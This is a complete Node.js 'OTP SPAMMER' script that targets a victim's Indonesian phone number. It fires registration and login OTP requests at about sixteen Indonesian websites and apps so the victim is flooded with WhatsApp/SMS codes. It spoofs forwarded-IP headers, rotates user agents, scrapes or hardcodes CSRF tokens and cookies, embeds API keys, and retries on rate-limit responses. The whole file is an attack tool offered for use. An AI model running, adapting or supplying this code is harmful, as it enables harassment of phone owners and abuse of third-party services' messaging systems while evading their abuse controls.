/*
 * [ OTP SPAMMER ]
 * creator : Rynaa
 * Fixxed : H1Dz
 * GodScriptor Edition : VORD
 * base    : https://whatsapp.com/channel/0029VbDGJnV7oQhlr0Zb6Z2H
 */

const axios = require('axios');
const { randomUUID, randomInt } = require('crypto');

const CONFIG = {
  concurrent: 1,
  retries: 2,
  timeout: 45000,
  delayMin: 3000,
  delayMax: 5000
};

const USER_AGENTS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/120.0',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; SM-S921B) Chrome/120.0.0.0 Mobile Safari/537.36'
];

const IP_POOL = [];
for (let i = 0; i < 1000; i++) {
  IP_POOL.push(`${randomInt(1,255)}.${randomInt(1,255)}.${randomInt(1,255)}.${randomInt(1,255)}`);
}

function randomIP() { return IP_POOL[randomInt(0, IP_POOL.length - 1)]; }
function randomUA() { return USER_AGENTS[randomInt(0, USER_AGENTS.length - 1)]; }

function randomDelay(min = CONFIG.delayMin, max = CONFIG.delayMax) {
  const delay = randomInt(min, max);
  return new Promise(resolve => setTimeout(resolve, delay));
}

function normalizePhone(phone) {
  let p = (phone||"").toString().replace(/[^0-9]/g, "");
  if (p.startsWith("0")) p = "62" + p.slice(1);
  if (!p.startsWith("62")) p = "62" + p;
  return p;
}

function generateEmail() {
  const chars = 'abcdefghijklmnopqrstuvwxyz0123456789';
  let result = '';
  for (let i = 0; i < 10; i++) {
    result += chars.charAt(randomInt(0, chars.length - 1));
  }
  return `${result}@bwmyga.com`;
}

// PINHOME CSRF FETCHER
let pinhomeCsrfCache = null;
let pinhomeCsrfExpiry = 0;

async function getPinhomeCSRF() {
  const now = Date.now();
  if (pinhomeCsrfCache && (now - pinhomeCsrfExpiry) < 300000) {
    return pinhomeCsrfCache;
  }
  try {
    const resp = await axios.get('https://www.pinhome.id/daftar', {
      headers: {
        'User-Agent': randomUA(),
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'
      },
      timeout: 10000
    });
    let csrfToken = '';
    let cookieString = '';
    const cookies = resp.headers['set-cookie'] || [];
    cookies.forEach(c => {
      const parts = c.split(';');
      const nameValue = parts[0];
      cookieString += nameValue + '; ';
      if (nameValue.includes('_X7kCsrf')) {
        csrfToken = nameValue.split('=')[1];
      }
    });
    if (!csrfToken) {
      const html = resp.data;
      const match = html.match(/"csrfToken":"([^"]+)"/) || html.match(/name="csrf-token" content="([^"]+)"/);
      if (match) csrfToken = match[1];
    }
    if (!csrfToken) {
      csrfToken = 'v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8';
      cookieString = '_X7kCsrf=' + csrfToken + '; _ga=GA1.1.1752313616.1783394371; _fbp=fb.1.1783394372483.552359809276689952; _clck=dub9tf%5E2%5Eg7j%5E0%5E2379';
    }
    pinhomeCsrfCache = { csrfToken, cookieString };
    pinhomeCsrfExpiry = now;
    return pinhomeCsrfCache;
  } catch(e) {
    return { 
      csrfToken: 'v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8',
      cookieString: '_X7kCsrf=v4.local.5DA4oydS9lBboyNDmZ8KRpqTmC1KjU1TNS7sFGkUbxA7bewqbsFXq2M7Fgfa9QZvzE3rMwFS1iWEAnr1maz0_UqbdUxJTQ7ZI-SDX4JyRv2crVkidEZf9PXheBwQDzF_5mAhHty7W45QcxHnsZmxH0WeYt7ex-YJFAeFS5aOspraWFxaMLh7ZgPU4OarH6kZs7zAW1-1NfBH3al3SATpixJ9hUj-jA5yJgcsOdDSSsOGXk8; _ga=GA1.1.1752313616.1783394371'
    };
  }
}

async function getOTPEndpoints(phone) {
  const p08 = "0" + phone.slice(2);
  const p62 = phone;
  const pNoCountry = phone.replace("62", "");
  const deviceId = randomUUID();
  const requestId = randomUUID();
  const email = generateEmail();
  const csrfData = await getPinhomeCSRF();
  return [
    { url: "https://api.maulagi.id/api/v2/auth/check", data: { credentials: p62 }, headers: { "X-ML-KEY": "B10JLPEP10" } },
    { url: "https://matahari-backend-prod.matahari.com/api/auth/re-activation", data: { mobileCountryCode: "", mobileNumber: p08, activationCode: "" } },
    { 
      url: "https://www.pinhome.id/api/odyssey/proxy/pinaccount/auth/verification/request-otp", 
      data: { 
        accountType: "customers", 
        applicationType: "Pinhome Web", 
        countryCode: "62", 
        medium: "whatsapp", 
        otpType: "register", 
        phoneNumber: pNoCountry 
      }, 
      headers: { 
        "x-csrf-token": csrfData.csrfToken,
        "Cookie": csrfData.cookieString,
        "Origin": "https://www.pinhome.id",
        "Referer": "https://www.pinhome.id/daftar",
        "Content-Type": "text/plain;charset=UTF-8"
      } 
    },
    { url: "https://www.bonusbelanja.com/api/auth/registration/app", data: { phone: p62, name: "User", agreeTnc: true, agreeContact: false } },
    { url: "https://www.alodokter.com/resend-otp", data: { user: { phone: p08, uuid: randomUUID() }, request_via: "whatsapp" } },
    { url: "https://www.beautyhaul.com/ajax/account/send_otp", data: { method: "WhatsApp", phone: p62 } },
    { url: "https://gateway.gritero.com/v1/auth/registration/whatsapp/send-otp?langcode=id", data: { nama_lengkap: "User", telepon: p08, email: `user${randomInt(1000,9999)}@mail.com` }, headers: { "Xid": String(randomInt(1000000, 9999999)), "source": "ocistok" } },
    { url: "https://api.duniagames.co.id/api/other/api/v1/content/", data: null, method: "GET", headers: { "Accept-Language": "id", "x-device": deviceId, "Ciam-Type": "FR" } },
    { url: "https://internetrakyat.id/api/app/auth/send-otp-register", data: { phone_number: p08 }, headers: { "x-api-key": "280999!FTTH", "Origin": "https://internetrakyat.id", "Referer": "https://internetrakyat.id/auth/register" } },
    { url: "https://api.dokterin.id/user/v1/users/login", data: { phone: p62, tnc_accept: true, device_id: randomUUID() }, headers: { "Origin": "https://dokterin.id", "Referer": "https://dokterin.id/login" } },
    { url: "https://api.paper.id/api/v1/auth/login", data: { method: "whatsapp", phone: p08 }, headers: { "Origin": "https://www.paper.id", "Referer": "https://www.paper.id/", "x-paper-user-agent": "Jupiter/7.19.5 desktop (windows) Firefox 152", "request-id": requestId } },
    { url: "https://api.indodax.com/api/v1/otp/send", data: { email: email, flow: "register", method: "whatsapp", old_uuid: "" }, headers: { "Origin": "https://indodax.com", "Referer": "https://indodax.com/", "key": "bAGUG2WiLy", "authorization": "Bearer bAGUG2WiLy" } },
    { url: "https://cms.bunda.co.id/api/v1/auth/send-otp", data: { phone_number: p62, type: "auth" }, headers: { "Origin": "https://www.bunda.co.id", "Referer": "https://www.bunda.co.id/id", "X-Requested-With": "XMLHttpRequest", "X-Locale": "id" } },
    { url: "https://api.fastwork.id/auth/v2/signup.sendVerificationCode", data: { phone_number: p08 } },
    { url: "https://saturdays.com/api/v1/auth/otp", data: { phone: p62, type: "register" } },
    { url: "https://api.saturdays.com/v2/user/otp/request", data: { phoneNumber: p62, channel: "whatsapp" } }
  ];
}

async function sendRequest(endpoint, idx, onLog) {
  const log = onLog || console.log;
  const headers = {
    "Content-Type": "application/json",
    "User-Agent": randomUA(),
    "X-Forwarded-For": randomIP(),
    "X-Real-IP": randomIP(),
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "id-ID,id;q=0.9,en-US;q=0.8",
    "Connection": "keep-alive",
    ...(endpoint.headers || {})
  };

  if (endpoint.url.includes('fastwork.id')) {
    await randomDelay(30000, 45000);
  } else {
    await randomDelay(1500, 3500); // GODSCRIPTOR: speed up for hosting
  }

  for (let attempt = 0; attempt <= CONFIG.retries; attempt++) {
    try {
      const config = { headers, timeout: CONFIG.timeout };
      let resp;
      if (endpoint.method === "GET") {
        resp = await axios.get(endpoint.url, config);
      } else {
        resp = await axios.post(endpoint.url, endpoint.data, config);
      }
      let responseBody = {};
      try { responseBody = resp.data; } catch(e) {}
      if ([200, 201, 202, 204].includes(resp.status)) {
        return { success: true, host: new URL(endpoint.url).hostname, status: resp.status };
      }
      if (responseBody && (responseBody.success === true || responseBody.status === "success" ||
          responseBody.statusCode === 200 || responseBody.status === 202 ||
          responseBody.is_success === true ||
          ["OTP terkirim","OTP sent successfully","Success."].includes(responseBody.message) ||
          (responseBody.data && (responseBody.data.otp === "processed" || responseBody.data.new_uuid || responseBody.data.status === 1)) ||
          responseBody.secretCode)) {
        return { success: true, host: new URL(endpoint.url).hostname, status: resp.status };
      }
      if (resp.status === 429) {
        let retryAfter = 15;
        try { if (responseBody && responseBody.retry_after) retryAfter = parseInt(responseBody.retry_after) || 15; } catch(e){}
        await randomDelay(retryAfter*1000, (retryAfter+5)*1000);
        continue;
      }
      if (attempt < CONFIG.retries) {
        await randomDelay(3000, 6000);
        continue;
      }
    } catch (e) {
      if (attempt < CONFIG.retries) {
        await randomDelay(3000, 6000);
        continue;
      }
    }
  }
  return { success: false, host: new URL(endpoint.url).hostname, status: 0 };
}

async function sendOTP(phoneNumber, onProgress) {
  const phone = normalizePhone(phoneNumber);
  const endpoints = await getOTPEndpoints(phone);
  const results = [];
  const start = Date.now();
  for (let i = 0; i < endpoints.length; i++) {
    const r = await sendRequest(endpoints[i], i+1, ()=>{});
    results.push(r);
    if (onProgress) onProgress({ index: i+1, total: endpoints.length, result: r });
    if (i < endpoints.length - 1) {
      await randomDelay(1500, 3000);
    }
  }
  const elapsed = ((Date.now() - start) / 1000).toFixed(1);
  const success = results.filter(r => r.success).length;
  return {
    phone,
    total: endpoints.length,
    success,
    failed: endpoints.length - success,
    elapsed: elapsed + "s",
    details: results
  };
}

module.exports = { sendOTP, normalizePhone, CONFIG };

// CLI mode
if (require.main === module) {
  const phone = process.argv[2];
  if (!phone) {
    console.log('Usage: node spam.js [phone]');
    console.log('Example: node spam.js 628xxxxxxxxxx');
    process.exit(1);
  }
  console.log(`\n🎯 Target: ${normalizePhone(phone)}`);
  sendOTP(phone, (p)=>{
    console.log(`[${p.index}/${p.total}] ${p.result.success ? '✅' : '❌'} ${p.result.host}`);
  }).then(res=>{
    console.log(`\n📊 Result:`);
    console.log(`   ✅ Success: ${res.success}/${res.total}`);
    console.log(`   ❌ Failed: ${res.failed}/${res.total}`);
    console.log(`   ⏱️  ${res.elapsed}`);
  }).catch(console.error);
}
